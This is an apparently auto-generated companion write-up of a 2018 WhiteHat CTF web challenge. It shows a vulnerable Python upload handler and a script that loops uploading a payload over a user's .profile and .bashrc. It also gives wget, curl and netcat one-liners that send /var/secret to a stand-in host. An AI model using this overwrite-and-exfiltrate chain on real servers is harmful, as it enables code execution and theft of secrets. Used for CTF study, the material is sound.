# Web 01 (web, 100p, 46 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9DBDB25242398D74`
> Repository: p4-team/ctf
> Original path: 2018-08-18-whitehat/web01/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-08-18-whitehat/web01/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** 2018 08 18 Whitehat
**Difficulty:** 

## Description

Public 2018 08 18 whitehat write-up for Web 01 (web, 100p, 46 solved).

## Concept

Public 2018 08 18 whitehat write-up for Web 01 (web, 100p, 46 solved).

## Objective

Reproduce the documented solution for Web 01 (web, 100p, 46 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, wget, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
manhndd is running a service file upload at web01.grandprix.whitehatvn.com, it is restored every 2 minutes. 
Every 1 minute after service starts, he ssh into server to check /var/secret. 
Can you get it?

Note: Player shouldn't Dos web01, you can get source code and run in local

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
fn = re.findall(r'Content-Disposition.*name="file"; filename="(.*)"', line)
if not fn:
    return (False, "Can't find out file name...")
path = self.translate_path(self.path)
fn = os.path.join(path, fn[0])
if "index" in fn.lower():
    return (False, "Can't create file to write, do you have permission to write?")
line = self.rfile.readline()
remainbytes -= len(line)
line = self.rfile.readline()
remainbytes -= len(line)
try:
    out = open(fn, 'wb')
except IOError:
    return (False, "Can't create file to write, do you have permission to write?")
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
from time import sleep

import requests

def main():
    while True:
        url = 'http://web01.grandprix.whitehatvn.com/'
        files = {'file': ('/home/manhndd/.profile', open('payload.txt', 'rb'))}
        r = requests.post(url, files=files, headers={"referer": "dupa.pl"})
        print(r.text)
        files = {'file': ('/home/manhndd/.bashrc', open('payload.txt', 'rb'))}
        r = requests.post(url, files=files, headers={"referer": "dupa.pl"})
        print(r.text)
        sleep(1)
main()
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
wget --post-file=/var/secret http://our.host;
curl -F "file=@/var/secret" http://our.host;
cat /var/secret | nc our.host port;
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-08-18-whitehat/web01/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-08-18-whitehat/web01/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
